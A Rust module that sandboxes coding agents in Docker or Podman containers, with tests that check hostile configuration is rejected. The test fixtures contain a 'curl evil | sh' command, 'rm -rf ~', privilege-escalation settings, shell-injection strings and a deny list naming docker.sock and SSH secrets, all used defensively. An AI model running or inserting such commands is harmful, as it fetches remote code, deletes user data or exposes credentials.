//! Agents in an isolated container: the tab's terminal runs `docker run` or `podman run` instead of a
//! local shell, so the agent sees only the workspace folder.
//!
//! Isolation: only the workspace is mounted (read-write), plus a named volume as the container home that
//! keeps the agent's own login. No host home, SSH agent or runtime socket. All capabilities dropped,
//! no-new-privileges, and the host uid so files keep their owner.
//!
//! `.devcontainer/devcontainer.json` is repository content and is not trusted: only `image` and
//! `build.dockerfile`/`build.context` are read. Lifecycle commands, mounts, run arguments, privileges,
//! capabilities, features and environment from the file are never used.

use std::path::{Component, Path, PathBuf};

use crate::sessions::shell_quote;

/// Where the workspace and the container home are mounted.
pub const WORKSPACE: &str = "/workspace";
pub const HOME: &str = "/home/cozzle";
/// Where the Linux host's cozzle CLI is mounted read-only (the agent hook bridge).
pub const CLI: &str = "/opt/cozzle/cozzle";

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Runtime {
    Docker,
    Podman,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Found {
    pub runtime: Runtime,
    pub program: PathBuf,
}

impl Runtime {
    /// The name the container reaches the host by. Both forward it to the host's loopback on macOS.
    pub fn host_alias(self) -> &'static str {
        match self {
            Runtime::Docker => "host.docker.internal",
            Runtime::Podman => "host.containers.internal",
        }
    }
}

/// Podman run by a normal user is rootless, so it is preferred when both exist.
pub fn pick(podman: Option<PathBuf>, docker: Option<PathBuf>, root: bool) -> Option<Found> {
    let podman = podman.map(|program| Found { runtime: Runtime::Podman, program });
    let docker = docker.map(|program| Found { runtime: Runtime::Docker, program });
    if root { docker.or(podman) } else { podman.or(docker) }
}

/// The container runtime on PATH or in a common install folder. Unix only: the launch goes through `sh`.
#[cfg(unix)]
pub fn detect() -> Option<Found> {
    let root = crate::pty_proto::my_uid() == 0;
    pick(crate::agent_bin::find("podman"), crate::agent_bin::find("docker"), root)
}

#[cfg(not(unix))]
pub fn detect() -> Option<Found> {
    None
}

/// Image references: registry, path, tag and digest characters only, never an option.
pub fn image_ok(image: &str) -> bool {
    !image.is_empty()
        && image.len() <= 255
        && !image.starts_with('-')
        && image
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/' | ':' | '@'))
}

/// A host path for `--mount`: absolute, no characters that end or quote a mount field.
fn mount_path_ok(path: &Path) -> bool {
    let Some(text) = path.to_str() else {
        return false;
    };
    path.is_absolute()
        && !text.chars().any(|c| c.is_control() || matches!(c, ',' | '"' | '\''))
        && path.components().all(|c| !matches!(c, Component::ParentDir | Component::CurDir))
}

fn env_ok(key: &str, value: &str) -> bool {
    key.chars().next().is_some_and(|c| c.is_ascii_uppercase() || c == '_')
        && key.chars().all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
        && !value.chars().any(|c| c == '\0' || c == '\n' || c == '\r')
}

/// FNV-1a: stable across builds, unlike the std hasher.
pub fn key(text: &str) -> String {
    let hash = text
        .bytes()
        .fold(0xcbf29ce484222325u64, |h, b| (h ^ b as u64).wrapping_mul(0x100000001b3));
    format!("{hash:016x}")
}

/// The config volume of a workspace (worktrees use their repository, so one login covers them).
pub fn volume_name(repo: &Path) -> String {
    format!("cozzle-home-{}", key(&repo.to_string_lossy()))
}

/// Everything one `run` needs.
pub struct Spec<'a> {
    pub runtime: Runtime,
    pub name: &'a str,
    pub image: &'a str,
    pub workspace: &'a Path,
    /// The user's home: the workspace may not be it or contain it.
    pub home: Option<&'a Path>,
    pub volume: &'a str,
    pub uid: u32,
    pub gid: u32,
    pub network: bool,
    pub env: &'a [(String, String)],
    /// The host CLI to mount read-only, only when it runs inside a Linux container.
    pub cli: Option<&'a Path>,
    /// The line the container shell runs first.
    pub command: &'a str,
}

/// The shell that runs the agent line, then stays open as a shell.
fn shell_line(command: &str) -> String {
    format!("{command}; command -v bash >/dev/null 2>&1 && exec bash -l; exec sh -l")
}

/// Arguments after the runtime program for the agent's container. Errors are locale keys.
pub fn run_args(spec: &Spec) -> Result<Vec<String>, &'static str> {
    if !image_ok(spec.image) {
        return Err("container.error.image");
    }
    let workspace = spec.workspace;
    if !mount_path_ok(workspace)
        || workspace.parent().is_none()
        || spec.home.is_some_and(|home| home.starts_with(workspace))
    {
        return Err("container.error.path");
    }
    if spec.cli.is_some_and(|cli| !mount_path_ok(cli)) {
        return Err("container.error.path");
    }
    if spec.env.iter().any(|(k, v)| !env_ok(k, v)) {
        return Err("container.error.env");
    }
    let s = |t: &str| t.to_owned();
    let mut args = vec![
        s("run"),
        s("--rm"),
        s("-it"),
        format!("--name={}", spec.name),
        s("--hostname=cozzle"),
        s("--cap-drop=ALL"),
        s("--security-opt=no-new-privileges"),
        format!("--user={}:{}", spec.uid, spec.gid),
        format!("--workdir={WORKSPACE}"),
        format!(
            "--mount=type=bind,src={},dst={WORKSPACE}",
            workspace.display()
        ),
    ];
    match spec.runtime {
        // Rootless podman maps the host uid to itself; `:U` hands the new volume to that user.
        Runtime::Podman => {
            args.push(s("--userns=keep-id"));
            args.push(format!("--volume={}:{HOME}:U", spec.volume));
        }
        Runtime::Docker => args.push(format!("--mount=type=volume,src={},dst={HOME}", spec.volume)),
    }
    if let Some(cli) = spec.cli {
        args.push(format!(
            "--mount=type=bind,src={},dst={CLI},readonly",
            cli.display()
        ));
    }
    if !spec.network {
        args.push(s("--network=none"));
    }
    for (k, v) in [("HOME", HOME), ("TERM", "xterm-256color"), ("COZZLE_CONTAINER", "1")]
        .iter()
        .map(|(k, v)| (*k, *v))
        .chain(spec.env.iter().map(|(k, v)| (k.as_str(), v.as_str())))
    {
        // Always `KEY=VALUE`: a bare `-e KEY` would copy the host's value.
        args.push(format!("--env={k}={v}"));
    }
    args.extend([
        s("--entrypoint=/bin/sh"),
        s("--"),
        s(spec.image),
        s("-c"),
        shell_line(spec.command),
    ]);
    Ok(args)
}

/// Docker creates a new named volume owned by root: give it to the host uid once, with only CHOWN,
/// no network and nothing else mounted.
pub fn chown_args(volume: &str, image: &str, uid: u32, gid: u32) -> Vec<String> {
    [
        "run",
        "--rm",
        "--network=none",
        "--cap-drop=ALL",
        "--cap-add=CHOWN",
        "--security-opt=no-new-privileges",
        "--user=0:0",
        "--entrypoint=chown",
    ]
    .iter()
    .map(|a| (*a).to_owned())
    .chain([
        format!("--mount=type=volume,src={volume},dst=/h"),
        "--".to_owned(),
        image.to_owned(),
        format!("{uid}:{gid}"),
        "/h".to_owned(),
    ])
    .collect()
}

/// `build` arguments for a devcontainer Dockerfile the user agreed to build.
pub fn build_args(build: &Build, tag: &str) -> Vec<String> {
    vec![
        "build".to_owned(),
        format!("--file={}", build.dockerfile.display()),
        format!("--tag={tag}"),
        "--".to_owned(),
        build.context.display().to_string(),
    ]
}

/// The `sh -c` text that runs each step in order and becomes the last one. Every word is quoted.
pub fn script(program: &Path, steps: &[Vec<String>]) -> String {
    let program = shell_quote(&program.to_string_lossy());
    let line = |args: &Vec<String>| {
        std::iter::once(program.clone())
            .chain(args.iter().map(|a| shell_quote(a)))
            .collect::<Vec<_>>()
            .join(" ")
    };
    let (last, before) = steps.split_last().expect("at least the run step");
    let mut out: Vec<String> = before.iter().map(line).collect();
    out.push(format!("exec {}", line(last)));
    out.join(" && ")
}

/// The agent line inside the container. Through the mounted CLI when it reaches the app, so Claude Code
/// gets cozzle's hooks; otherwise the agent as typed. `agent` comes from the `agent_cli` table.
pub fn agent_line(agent: &str) -> String {
    format!(
        "if [ -x \"$COZZLE_CLI\" ] && __cz=$(\"$COZZLE_CLI\" agent-args {agent}); then eval \"$__cz\"; else {agent}; fi"
    )
}

/// `rm -f` stops and removes the container; the config volume stays.
pub fn remove(program: &Path, name: &str) {
    let child = std::process::Command::new(program)
        .args(["rm", "-f", "--", name])
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn();
    if let Ok(mut child) = child {
        std::thread::spawn(move || child.wait());
    }
}

/// The message key for a container terminal that ended abnormally. 125-127 come from the runtime itself.
pub fn exit_key(code: Option<i32>) -> &'static str {
    match code {
        Some(125..=127) => "container.error.start",
        _ => "container.error.closed",
    }
}

/// A container tab's runtime state. Dropping it removes the container and ends its hook token.
pub struct Running {
    pub program: PathBuf,
    pub name: String,
    /// The `sh -c` text the terminal runs.
    pub script: String,
    pub token: Option<String>,
}

impl Drop for Running {
    fn drop(&mut self) {
        remove(&self.program, &self.name);
        if let Some(token) = self.token.take() {
            crate::ipc::revoke(&token);
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Build {
    pub dockerfile: PathBuf,
    pub context: PathBuf,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Devcontainer {
    pub image: Option<String>,
    pub build: Option<Build>,
    /// Keys present in the file that cozzle never uses (lifecycle commands, mounts, run arguments, ...).
    pub ignored: Vec<String>,
}

/// Keys read from devcontainer.json. Everything else is ignored.
const READ_KEYS: &[&str] = &["image", "build", "name", "$schema"];
const MAX_FILE: u64 = 256 * 1024;

/// `<root>/.devcontainer/devcontainer.json`, when it is a plain small file.
pub fn devcontainer(root: &Path) -> Option<Devcontainer> {
    let dir = root.join(".devcontainer");
    let file = dir.join("devcontainer.json");
    let meta = std::fs::symlink_metadata(&file).ok()?;
    if !meta.is_file() || meta.len() > MAX_FILE {
        return None;
    }
    parse_devcontainer(&std::fs::read_to_string(&file).ok()?, root, &dir)
}

/// Parses devcontainer.json text (comments and trailing commas allowed). `dir` holds the file.
pub fn parse_devcontainer(text: &str, root: &Path, dir: &Path) -> Option<Devcontainer> {
    let value: serde_json::Value = serde_json::from_str(&strip_jsonc(text)).ok()?;
    let object = value.as_object()?;
    let image = object
        .get("image")
        .and_then(|i| i.as_str())
        .filter(|i| image_ok(i))
        .map(str::to_owned);
    let build = object.get("build").and_then(|b| {
        let dockerfile = inside(root, dir, b.get("dockerfile")?.as_str()?)?;
        let context = inside(root, dir, b.get("context").and_then(|c| c.as_str()).unwrap_or("."))?;
        (mount_path_ok(&dockerfile) && mount_path_ok(&context)).then_some(Build { dockerfile, context })
    });
    let mut ignored: Vec<String> = object
        .keys()
        .filter(|k| !READ_KEYS.contains(&k.as_str()))
        .cloned()
        .collect();
    if object.get("build").is_some_and(|b| b.get("args").is_some()) {
        ignored.push("build.args".to_owned());
    }
    ignored.sort();
    Some(Devcontainer { image, build, ignored })
}

/// `base/rel` when it stays inside `root`, lexically and after following links that exist.
fn inside(root: &Path, base: &Path, rel: &str) -> Option<PathBuf> {
    if rel.is_empty() || rel.chars().any(char::is_control) || Path::new(rel).is_absolute() {
        return None;
    }
    let mut out = PathBuf::new();
    for part in base.join(rel).components() {
        match part {
            Component::ParentDir => {
                out.pop();
            }
            Component::CurDir => {}
            other => out.push(other),
        }
    }
    if !out.starts_with(root) {
        return None;
    }
    // A link inside the repository must not send a folder outside it as build context.
    if let Ok(real) = std::fs::canonicalize(&out) {
        let real_root = std::fs::canonicalize(root).ok()?;
        if !real.starts_with(real_root) {
            return None;
        }
    }
    Some(out)
}

/// JSON with comments and trailing commas to plain JSON.
fn strip_jsonc(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    let mut in_string = false;
    while let Some(c) = chars.next() {
        if in_string {
            out.push(c);
            match c {
                '\\' => out.extend(chars.next()),
                '"' => in_string = false,
                _ => {}
            }
            continue;
        }
        match (c, chars.peek()) {
            ('"', _) => {
                in_string = true;
                out.push(c);
            }
            ('/', Some('/')) => {
                for c in chars.by_ref() {
                    if c == '\n' {
                        out.push('\n');
                        break;
                    }
                }
            }
            ('/', Some('*')) => {
                chars.next();
                let mut last = ' ';
                for c in chars.by_ref() {
                    if last == '*' && c == '/' {
                        break;
                    }
                    last = c;
                }
            }
            _ => out.push(c),
        }
    }
    // Drop a comma that only whitespace separates from a closing bracket (outside strings).
    let mut clean = String::with_capacity(out.len());
    let mut in_string = false;
    let mut escaped = false;
    let bytes: Vec<char> = out.chars().collect();
    for (i, &c) in bytes.iter().enumerate() {
        if in_string {
            clean.push(c);
            if escaped {
                escaped = false;
            } else if c == '\\' {
                escaped = true;
            } else if c == '"' {
                in_string = false;
            }
            continue;
        }
        if c == '"' {
            in_string = true;
        }
        if c == ','
            && bytes[i + 1..]
                .iter()
                .find(|c| !c.is_whitespace())
                .is_some_and(|c| matches!(c, '}' | ']'))
        {
            continue;
        }
        clean.push(c);
    }
    clean
}

#[cfg(test)]
mod tests {
    use super::*;

    fn spec<'a>(workspace: &'a Path, env: &'a [(String, String)]) -> Spec<'a> {
        Spec {
            runtime: Runtime::Docker,
            name: "cozzle-7-1",
            image: "ghcr.io/acme/dev:1@sha256:abc",
            workspace,
            home: Some(Path::new("/Users/me")),
            volume: "cozzle-home-0123456789abcdef",
            uid: 501,
            gid: 20,
            network: true,
            env,
            cli: None,
            command: "claude",
        }
    }

    #[test]
    fn run_args_are_exactly_the_isolated_set() {
        let env = vec![("COZZLE_TAB".to_owned(), "7".to_owned())];
        let args = run_args(&spec(Path::new("/Users/me/code/app"), &env)).unwrap();
        assert_eq!(
            args,
            [
                "run",
                "--rm",
                "-it",
                "--name=cozzle-7-1",
                "--hostname=cozzle",
                "--cap-drop=ALL",
                "--security-opt=no-new-privileges",
                "--user=501:20",
                "--workdir=/workspace",
                "--mount=type=bind,src=/Users/me/code/app,dst=/workspace",
                "--mount=type=volume,src=cozzle-home-0123456789abcdef,dst=/home/cozzle",
                "--env=HOME=/home/cozzle",
                "--env=TERM=xterm-256color",
                "--env=COZZLE_CONTAINER=1",
                "--env=COZZLE_TAB=7",
                "--entrypoint=/bin/sh",
                "--",
                "ghcr.io/acme/dev:1@sha256:abc",
                "-c",
                "claude; command -v bash >/dev/null 2>&1 && exec bash -l; exec sh -l",
            ]
        );
        // Nothing that widens access, ever.
        for bad in ["--privileged", "docker.sock", "SSH_AUTH_SOCK", ".ssh", "--cap-add", "/Users/me,"] {
            assert!(!args.iter().any(|a| a.contains(bad)), "{bad}");
        }
        // Every mount is the workspace, the config volume or (Linux) the read-only CLI.
        let mounts: Vec<_> = args.iter().filter(|a| a.starts_with("--mount") || a.starts_with("--volume")).collect();
        assert_eq!(mounts.len(), 2);
    }

    #[test]
    fn podman_network_and_cli_options() {
        let mut s = spec(Path::new("/srv/app"), &[]);
        s.runtime = Runtime::Podman;
        s.network = false;
        s.cli = Some(Path::new("/usr/lib/cozzle/cozzle-cli"));
        let args = run_args(&s).unwrap();
        assert!(args.contains(&"--userns=keep-id".to_owned()));
        assert!(args.contains(&"--volume=cozzle-home-0123456789abcdef:/home/cozzle:U".to_owned()));
        assert!(args.contains(&"--network=none".to_owned()));
        assert!(args.contains(&"--mount=type=bind,src=/usr/lib/cozzle/cozzle-cli,dst=/opt/cozzle/cozzle,readonly".to_owned()));
        // The image comes right after `--`, so it can never be read as an option.
        let end = args.iter().position(|a| a == "--").unwrap();
        assert_eq!(args[end + 1], s.image);
    }

    #[test]
    fn rejects_hostile_paths_images_and_env() {
        for path in [
            "/a,dst=/etc,readonly=false",
            "/a\"b",
            "/a'b",
            "/a\nb",
            "relative/app",
            "/a/../b",
            "/",
            // The home itself or a folder that contains it would mount the user's secrets.
            "/Users/me",
            "/Users",
        ] {
            assert_eq!(run_args(&spec(Path::new(path), &[])), Err("container.error.path"), "{path:?}");
        }
        for image in ["-v/:/h", "a b", "a;rm", "", "img\n", "$(x)"] {
            let mut s = spec(Path::new("/srv/app"), &[]);
            s.image = image;
            assert_eq!(run_args(&s), Err("container.error.image"), "{image:?}");
        }
        for (k, v) in [("lower", "x"), ("A B", "x"), ("OK", "a\nb"), ("", "x")] {
            let env = vec![(k.to_owned(), v.to_owned())];
            assert_eq!(run_args(&spec(Path::new("/srv/app"), &env)), Err("container.error.env"));
        }
        let mut s = spec(Path::new("/srv/app"), &[]);
        s.cli = Some(Path::new("/opt/a,dst=/x"));
        assert_eq!(run_args(&s), Err("container.error.path"));
    }

    #[test]
    fn script_quotes_every_word() {
        let steps = vec![
            vec!["build".to_owned(), "--file=/r/it's $(x)".to_owned()],
            vec!["run".to_owned(), "-c".to_owned(), "a; b".to_owned()],
        ];
        assert_eq!(
            script(Path::new("/usr/local/bin/docker"), &steps),
            r#"'/usr/local/bin/docker' 'build' '--file=/r/it'\''s $(x)' && exec '/usr/local/bin/docker' 'run' '-c' 'a; b'"#
        );
    }

    #[test]
    fn chown_has_only_chown() {
        let args = chown_args("v", "img", 501, 20);
        assert!(args.contains(&"--cap-drop=ALL".to_owned()) && args.contains(&"--cap-add=CHOWN".to_owned()));
        assert!(args.contains(&"--network=none".to_owned()));
        assert_eq!(&args[args.len() - 4..], ["--", "img", "501:20", "/h"]);
    }

    #[test]
    fn prefers_rootless_podman() {
        let (p, d) = (Some(PathBuf::from("/p")), Some(PathBuf::from("/d")));
        assert_eq!(pick(p.clone(), d.clone(), false).unwrap().runtime, Runtime::Podman);
        assert_eq!(pick(p.clone(), d.clone(), true).unwrap().runtime, Runtime::Docker);
        assert_eq!(pick(None, d, false).unwrap().runtime, Runtime::Docker);
        assert_eq!(pick(p, None, true).unwrap().runtime, Runtime::Podman);
        assert!(pick(None, None, false).is_none());
    }

    #[test]
    fn devcontainer_reads_only_safe_fields() {
        let root = Path::new("/r");
        let dir = root.join(".devcontainer");
        let text = r#"{
            // comment
            "name": "x", /* block */
            "image": "mcr.microsoft.com/devcontainers/base:ubuntu",
            "build": { "dockerfile": "Dockerfile", "context": "..", "args": { "A": "1" } },
            "postCreateCommand": "curl evil | sh",
            "initializeCommand": ["rm", "-rf", "~"],
            "runArgs": ["--privileged"],
            "mounts": ["source=${localEnv:HOME},target=/h,type=bind"],
            "capAdd": ["SYS_ADMIN"],
            "privileged": true,
            "containerEnv": { "LD_PRELOAD": "/x" },
            "url": "http://a//b", // a string with slashes stays
        }"#;
        let d = parse_devcontainer(text, root, &dir).unwrap();
        assert_eq!(d.image.as_deref(), Some("mcr.microsoft.com/devcontainers/base:ubuntu"));
        assert_eq!(
            d.build,
            Some(Build { dockerfile: dir.join("Dockerfile"), context: root.to_path_buf() })
        );
        assert_eq!(
            d.ignored,
            [
                "build.args",
                "capAdd",
                "containerEnv",
                "initializeCommand",
                "mounts",
                "postCreateCommand",
                "privileged",
                "runArgs",
                "url"
            ]
        );
    }

    #[test]
    fn devcontainer_rejects_escapes_and_bad_images() {
        let root = Path::new("/r");
        let dir = root.join(".devcontainer");
        let d = parse_devcontainer(
            r#"{"image": "--privileged", "build": {"dockerfile": "../../etc/x"}}"#,
            root,
            &dir,
        )
        .unwrap();
        assert_eq!((d.image, d.build), (None, None));
        let d = parse_devcontainer(r#"{"build": {"dockerfile": "/etc/x"}}"#, root, &dir).unwrap();
        assert_eq!(d.build, None);
        let d = parse_devcontainer(r#"{"build": {"dockerfile": "D", "context": "../.."}}"#, root, &dir).unwrap();
        assert_eq!(d.build, None);
        assert!(parse_devcontainer("not json", root, &dir).is_none());
    }

    #[cfg(unix)]
    #[test]
    fn devcontainer_context_link_cannot_leave_the_repository() {
        let base = std::env::temp_dir().join(format!("cozzle-dc-{}", std::process::id()));
        let root = base.join("repo");
        let dir = root.join(".devcontainer");
        std::fs::create_dir_all(&dir).unwrap();
        std::os::unix::fs::symlink(&base, dir.join("out")).unwrap();
        std::fs::write(
            dir.join("devcontainer.json"),
            r#"{"build": {"dockerfile": "Dockerfile", "context": "out"}, "postStartCommand": "x"}"#,
        )
        .unwrap();
        let d = devcontainer(&root).unwrap();
        assert_eq!(d.build, None);
        assert_eq!(d.ignored, ["postStartCommand"]);
        std::fs::remove_dir_all(&base).ok();
    }

    /// Runs the launch script against a stub runtime that records each call's arguments, one per line,
    /// so what the real runtime would receive (after the shell) is checked without pulling an image.
    #[cfg(unix)]
    #[test]
    fn stub_runtime_receives_exactly_the_arguments() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("cozzle-stub-rt-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let log = dir.join("calls");
        let stub = dir.join("docker");
        std::fs::write(
            &stub,
            format!("#!/bin/sh\nfor a in \"$@\"; do printf '%s\\n' \"$a\"; done >> '{}'\necho END >> '{}'\n", log.display(), log.display()),
        )
        .unwrap();
        std::fs::set_permissions(&stub, std::fs::Permissions::from_mode(0o755)).unwrap();
        // A hostile but mountable folder name: quotes, `$()` and `;` must reach the runtime as plain text.
        let workspace = dir.join("it is $(touch pwned); `x`");
        let env = vec![("COZZLE_TAB".to_owned(), "3".to_owned())];
        let s = spec(&workspace, &env);
        let run = run_args(&s).unwrap();
        let chown = chown_args(s.volume, s.image, 501, 20);
        let text = script(&stub, &[chown.clone(), run.clone()]);
        let status = std::process::Command::new("/bin/sh")
            .args(["-c", &text])
            .current_dir(&dir)
            .status()
            .unwrap();
        assert!(status.success());
        let calls = std::fs::read_to_string(&log).unwrap();
        let calls: Vec<Vec<&str>> = calls
            .split("END\n")
            .filter(|c| !c.is_empty())
            .map(|c| c.lines().collect())
            .collect();
        assert_eq!(calls, [chown.iter().map(String::as_str).collect::<Vec<_>>(), run.iter().map(String::as_str).collect()]);
        assert!(!dir.join("pwned").exists());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn names_and_lines() {
        assert_eq!(volume_name(Path::new("/a")), volume_name(Path::new("/a")));
        assert_ne!(volume_name(Path::new("/a")), volume_name(Path::new("/b")));
        assert!(volume_name(Path::new("/a")).starts_with("cozzle-home-"));
        assert!(agent_line("claude").contains("agent-args claude)"));
        assert_eq!(exit_key(Some(125)), "container.error.start");
        assert_eq!(exit_key(Some(1)), "container.error.closed");
        let b = Build { dockerfile: PathBuf::from("/r/D"), context: PathBuf::from("/r") };
        assert_eq!(build_args(&b, "t"), ["build", "--file=/r/D", "--tag=t", "--", "/r"]);
    }
}
